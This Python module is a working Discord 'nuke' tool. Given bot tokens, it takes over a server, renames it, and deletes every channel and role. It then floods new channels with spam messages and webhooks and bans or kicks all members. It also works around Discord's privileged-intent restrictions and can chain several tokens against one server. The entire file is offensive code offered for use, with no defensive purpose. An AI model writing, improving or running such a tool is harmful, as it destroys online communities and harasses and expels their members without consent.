"""Guild nuke driven by discord.py. Bot tokens only.

discord.py owns the websocket, the rate limiter and the retry loop, so every
call below is one line and the library's own error text is what gets printed
— `403 Forbidden (error code: 50001): Missing Access` instead of a bare status.

No privileged intents are used. Member enumeration goes through the REST
endpoint (`GET /guilds/{id}/members`) rather than `Guild.fetch_members`, which
demands `Intents.members`. That keeps the bot connectable on any application
without a developer-portal change.
"""

from __future__ import annotations

import asyncio
import logging
import random
import string

import discord

from .discord import (
    NukePlan,
    Preflight,
    SPAM_WORDS,
    _perm_name,
    normalize_guild_id,
    plan_steps,
    required_bits,
)
from .net import STOP

REASON = "mtool"
MEMBER_PAGE = 1000
MEMBER_CAP = 200_000

# discord.py logs the login banner at INFO; the pane wants the build, not that
logging.getLogger("discord").setLevel(logging.WARNING)


def _err(e: BaseException) -> str:
    """discord.py's own wording — status, reason phrase, error code, message."""
    if isinstance(e, discord.HTTPException):
        return str(e)
    return f"{type(e).__name__}: {e}"


def _rand_name(prefix: str) -> str:
    return prefix + "-" + "".join(
        random.choices(string.ascii_lowercase + string.digits, k=6)
    )


async def _batch(items, fn, concurrency: int, label: str) -> dict:
    """Run fn over items with `concurrency` workers pulling from one iterator.

    Returns {"ok", "fail", "reasons"} where reasons maps Discord's own error
    text to a count — a wall of 403s reads as one line, not four hundred.
    """
    state = {"ok": 0, "fail": 0, "reasons": {}}
    total = len(items)
    if not total:
        return state

    work = iter(list(items))
    lock = asyncio.Lock()
    step = max(1, total // 20)
    done = 0

    async def worker() -> None:
        nonlocal done
        while not STOP.is_set():
            try:
                item = next(work)
            except StopIteration:
                return
            reason = None
            try:
                await fn(item)
            except asyncio.CancelledError:
                raise
            except Exception as exc:
                reason = _err(exc)
            async with lock:
                if reason is None:
                    state["ok"] += 1
                else:
                    state["fail"] += 1
                    state["reasons"][reason] = state["reasons"].get(reason, 0) + 1
                done += 1
                if done % step == 0 or done == total:
                    print(f"[{label}] {done}/{total}", flush=True)

    await asyncio.gather(*(worker() for _ in range(max(1, min(concurrency, total)))))
    return state


def _tally(label: str, state: dict) -> None:
    line = f"[{label}] ok={state['ok']} failed={state['fail']}"
    if state["reasons"]:
        top = sorted(state["reasons"].items(), key=lambda kv: -kv[1])[:3]
        line += "  · " + "; ".join(f"{n}x {why}" for why, n in top)
    print(line, flush=True)


async def _all_members(client: discord.Client, guild_id: int,
                       cap: int = MEMBER_CAP) -> list[dict]:
    """Every member as raw payloads, paged over REST.

    No intent required, so this works on an application that has never touched
    the developer portal. Stops on the first short page, an error, or `cap`.
    """
    out: list[dict] = []
    after = None
    while len(out) < cap:
        if STOP.is_set():
            break
        try:
            batch = await client.http.get_members(guild_id, MEMBER_PAGE, after)
        except discord.HTTPException:
            break
        if not batch:
            break
        out.extend(batch)
        after = batch[-1].get("user", {}).get("id")
        if not after or len(batch) < MEMBER_PAGE:
            break
    return out


class _NukeBot(discord.Client):
    """Logs in, does the work once, closes. Never idles on the wire."""

    def __init__(self, gid: int, plan: NukePlan) -> None:
        intents = discord.Intents.none()
        intents.guilds = True          # enough for the cache, not privileged
        super().__init__(intents=intents, heartbeat_timeout=30.0)
        self._gid = gid
        self._plan = plan
        self._ran = False

    async def on_ready(self) -> None:
        if self._ran:
            return                      # reconnects must not run it twice
        self._ran = True
        try:
            await self._work()
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            print(f"[nuke] failed: {_err(exc)}", flush=True)
        finally:
            await self.close()

    # --- the pass ---------------------------------------------------------
    async def _work(self) -> None:
        plan, gid = self._plan, self._gid
        need = required_bits(plan)

        pf = Preflight()
        pf.mode = "bot"
        pf.guild_id = str(gid)
        pf.guild_count = len(self.guilds)
        if self.user is not None:
            pf.account = str(self.user)
            pf.account_id = str(self.user.id)

        guild = await self._resolve(pf)
        if guild is None:
            pf.ok = False
            pf.roster = [f"{g.id}  {g.name}" for g in self.guilds]
            pf.report("nuke", need)
            print("[nuke] nothing was changed.", flush=True)
            return

        await self._permissions(pf, guild)
        pf.ok = not pf.problems
        pf.report("nuke", need)
        if not pf.ok:
            print("[nuke] nothing was changed.", flush=True)
            return

        skip = self._skips(pf, need)
        if skip == "__all__":
            return

        await self._run(guild, skip)

    async def _resolve(self, pf: Preflight):
        """Cache first, REST second. Membership is the hard gate."""
        guild = self.get_guild(self._gid)
        if guild is not None:
            pf.guild_name = guild.name
            pf.member_count = guild.member_count or 0
            return guild
        try:
            guild = await self.fetch_guild(self._gid)
        except discord.NotFound:
            pf.problems.append(
                f"guild {self._gid} does not exist (deleted or wrong id)"
            )
        except discord.Forbidden as e:
            pf.problems.append(
                f"guild {self._gid} — discord answered 403: this bot is not a "
                f"member of it, or has no access to it"
            )
            pf.warnings.append(str(e))
        except discord.HTTPException as e:
            pf.problems.append(f"guild lookup failed: {_err(e)}")
        else:
            pf.guild_name = guild.name
            pf.member_count = guild.member_count or 0
        return None if pf.problems else guild

    async def _permissions(self, pf: Preflight, guild) -> None:
        """The bot's own role in the guild. Cache first, REST second."""
        member = guild.me
        if member is None and self.user is not None:
            try:
                member = await guild.fetch_member(self.user.id)
            except discord.HTTPException as e:
                pf.warnings.append(f"could not read my own member: {_err(e)}")
        if member is None:
            pf.warnings.append(
                "could not read this bot's permissions — running on membership "
                "alone, the plan will report the real status codes"
            )
            return
        perms = member.guild_permissions
        pf.perms = int(perms.value)
        pf.perms_known = True
        pf.perms_source = "discord.py guild.me.guild_permissions"
        pf.owner = guild.owner_id == member.id
        pf.admin = perms.administrator or pf.owner

    def _skips(self, pf: Preflight, need: int) -> set[str] | str:
        """Steps this account provably cannot do.

        ADMINISTRATOR grants every bit below it, so per-bit skipping only
        applies to a plain member with a role's worth of permissions.
        """
        active = [(l, b) for l, a, b in plan_steps(self._plan) if a]
        skip: set[str] = set()
        if not (pf.perms_known and not pf.owner and not pf.admin):
            return skip
        for label, bit in active:
            if not (pf.perms & bit):
                skip.add(label)
                print(f"[nuke] skip {label} — missing {_perm_name(bit)}", flush=True)
        if active and all(l in skip for l, _b in active):
            print("[nuke] this account is missing every permission the plan needs",
                  flush=True)
            print("[nuke] nothing was changed.", flush=True)
            return "__all"
        return skip

    async def _run(self, guild, skip: set[str]) -> None:
        plan = self._plan
        changed = 0
        active = [(l, b) for l, a, b in plan_steps(plan) if a]

        # The rename doubles as the write probe: one call that changes
        # nothing until it is accepted. A refusal ends the run here, before
        # anything destructive is touched.
        if active:
            target = plan.rename or guild.name
            try:
                await guild.edit(name=target, reason=REASON)
                changed += 1
                if plan.rename:
                    print(f"[nuke] rename -> ok  ({plan.rename!r})", flush=True)
                else:
                    print("[nuke] write probe -> ok, this account can change "
                          "the guild", flush=True)
            except discord.HTTPException as e:
                what = "rename" if plan.rename else "write probe"
                print(f"[nuke] {what} -> {_err(e)}", flush=True)
                print("[nuke] the account cannot write to this guild — stopping "
                      "before the destructive steps", flush=True)
                print("[nuke] nothing was changed.", flush=True)
                return

        chans: list = []
        if plan.delete_channels and "create/delete channels" not in skip:
            chans = list(guild.channels)
            print(f"[nuke] {len(chans)} channels", flush=True)
            st = await _batch(chans, lambda c: c.delete(reason=REASON),
                              plan.concurrency, "del-channel")
            _tally("del-channel", st)
            changed += st["ok"]

        if plan.delete_roles and "delete/rename roles" not in skip:
            roles = self._roles(guild)
            print(f"[nuke] {len(roles)} roles", flush=True)
            st = await _batch(roles, lambda r: r.delete(reason=REASON),
                              plan.concurrency, "del-role")
            _tally("del-role", st)
            changed += st["ok"]
        elif plan.role_rename and "delete/rename roles" not in skip:
            roles = self._roles(guild)
            print(f"[nuke] renaming {len(roles)} roles -> {plan.role_name}",
                  flush=True)
            st = await _batch(
                roles,
                lambda r: r.edit(name=plan.role_name, reason=REASON),
                plan.concurrency, "rename-role",
            )
            _tally("rename-role", st)
            changed += st["ok"]

        created = await self._create(guild, skip)
        changed += len(created)

        if plan.spam_per_channel:
            changed += await self._spam(created, chans, skip)

        if plan.webhook_spam and "webhook spam" not in skip:
            changed += await self._run_hooks(created, chans, skip)

        changed += await self._moderation(guild, skip)

        if changed:
            print(f"[nuke] plan complete — {changed} writes accepted", flush=True)
        else:
            print("[nuke] plan complete — 0 writes accepted, nothing changed",
                  flush=True)

    @staticmethod
    def _roles(guild) -> list:
        """A snapshot — the cache mutates under us as roles are deleted."""
        return [r for r in list(guild.roles)
                if not r.managed and r.name != "@everyone"]

    async def _create(self, guild, skip: set[str]) -> list:
        plan = self._plan
        if not plan.create_channels or "create/delete channels" in skip:
            return []
        made = []
        for i in range(plan.create_channels):
            if STOP.is_set():
                break
            try:
                ch = await guild.create_text_channel(
                    f"{plan.channel_name}-{i}", reason=REASON
                )
            except discord.HTTPException as e:
                print(f"[nuke] create channel {i + 1}/{plan.create_channels} -> "
                      f"{_err(e)} — stopping here", flush=True)
                break
            made.append(ch)
        if len(made) < plan.create_channels:
            print(f"[nuke] created {len(made)}/{plan.create_channels} channels",
                  flush=True)
        else:
            print(f"[nuke] created {len(made)} channels", flush=True)
        return made

    def _text_targets(self, created: list, chans: list, skip: set[str],
                      limit: int = 50) -> list:
        """New channels if we made any, else the ones already standing."""
        if created:
            return created
        if self._plan.delete_channels and "create/delete channels" not in skip:
            return []
        return [c for c in chans if isinstance(c, discord.TextChannel)][:limit]

    async def _spam(self, created, chans, skip) -> int:
        plan = self._plan
        targets = self._text_targets(created, chans, skip)
        if not targets:
            print("[nuke] spam skipped — no channels left to post in", flush=True)
            return 0
        text = plan.msg()
        print(f"[nuke] spamming {plan.spam_per_channel}x into {len(targets)} "
              f"channels: {text[:60]!r}", flush=True)

        async def send(ch) -> None:
            for _ in range(plan.spam_per_channel):
                if STOP.is_set():
                    return
                await ch.send(text)

        st = await _batch(targets, send, plan.concurrency, "spam")
        _tally("spam", st)
        return st["ok"]

    async def _run_hooks(self, created, chans, skip) -> int:
        plan = self._plan
        targets = self._text_targets(created, chans, skip, limit=20)
        if not targets:
            print("[nuke] webhook spam skipped — no channels to hook", flush=True)
            return 0
        hooks = 0
        count = plan.spam_per_channel or 20
        for ch in targets:
            if STOP.is_set():
                break
            try:
                wh = await ch.create_webhook(name=_rand_name("hook"),
                                             reason=REASON)
            except discord.HTTPException as e:
                print(f"[nuke] webhook create -> {_err(e)} — skipping the rest",
                      flush=True)
                break
            hooks += 1
            for _ in range(count):
                if STOP.is_set():
                    break
                try:
                    await wh.send(random.choice(SPAM_WORDS),
                                  username=_rand_name("x"))
                except discord.HTTPException:
                    pass
        print(f"[nuke] {hooks} webhooks fired", flush=True)
        return hooks

    async def _moderation(self, guild, skip) -> int:
        plan = self._plan
        label = "ban members" if plan.ban_all else (
            "kick members" if plan.kick_all else None)
        if not label or label in skip:
            return 0

        # The bot must never end up in its own ban list. If we cannot prove
        # which account this is, skip moderation rather than guess.
        me_id = str(self.user.id) if self.user else ""
        if not me_id:
            print("[nuke] could not identify this bot — skipping ban/kick "
                  "rather than risk the bot's own account", flush=True)
            return 0

        raw = await _all_members(self, self._gid)
        uids = [str(m.get("user", {}).get("id", "")) for m in raw]
        uids = [u for u in uids if u and u != me_id]
        short = "ban" if plan.ban_all else "kick"

        if not uids:
            if (guild.member_count or 0) > 1:
                print("[nuke] member list came back empty — discord returned "
                      "no members for this bot", flush=True)
            else:
                print("[nuke] 0 members", flush=True)
            return 0

        print(f"[nuke] {len(uids)} members", flush=True)
        if plan.ban_all:
            async def act(uid: str) -> None:
                await guild.ban(discord.Object(id=uid), reason=REASON)
        else:
            async def act(uid: str) -> None:
                await guild.kick(discord.Object(id=uid), reason=REASON)

        st = await _batch(uids, act, plan.concurrency, short)
        _tally(short, st)
        return st["ok"]


async def nuke(token: str, guild_id: str, plan: NukePlan) -> None:
    """Run the pass over a bot token. Returns after the gateway closes."""
    gid = normalize_guild_id(guild_id)
    if not gid:
        print(f"[nuke] guild id {guild_id!r} contains no digits", flush=True)
        print("[nuke] nothing was changed.", flush=True)
        return
    if not token:
        print("[nuke] no token given", flush=True)
        return

    raw = token.strip()
    if raw.lower().startswith("bot "):
        raw = raw[4:].strip()

    bot = _NukeBot(int(gid), plan)
    try:
        await bot.start(raw)
    except discord.LoginFailure as e:
        print(f"[nuke] token rejected: {e}", flush=True)
    except discord.PrivilegedIntentsRequired:
        print("[nuke] discord refused the gateway — this build asks for no "
              "privileged intents, so the application itself is restricted",
              flush=True)
    except discord.DiscordServerError as e:
        print(f"[nuke] discord server error: {_err(e)}", flush=True)
    except discord.HTTPException as e:
        print(f"[nuke] discord refused the connection: {_err(e)}", flush=True)
    except asyncio.CancelledError:
        raise
    except Exception as e:
        print(f"[nuke] failed: {_err(e)}", flush=True)
    finally:
        if not bot.is_closed():
            try:
                await bot.close()
            except Exception:
                pass


def nuke_many(tokens: list[str], guild_id: str, plan: NukePlan) -> None:
    """One pass per token, sequentially — same guild, separate accounts."""
    if not tokens:
        print("[nuke] no token given", flush=True)
        return
    for i, token in enumerate(tokens, 1):
        if STOP.is_set():
            print("[nuke] stopped", flush=True)
            return
        if len(tokens) > 1:
            print(f"\n[nuke] === account {i}/{len(tokens)} ===", flush=True)
        asyncio.run(nuke(token, guild_id, plan))
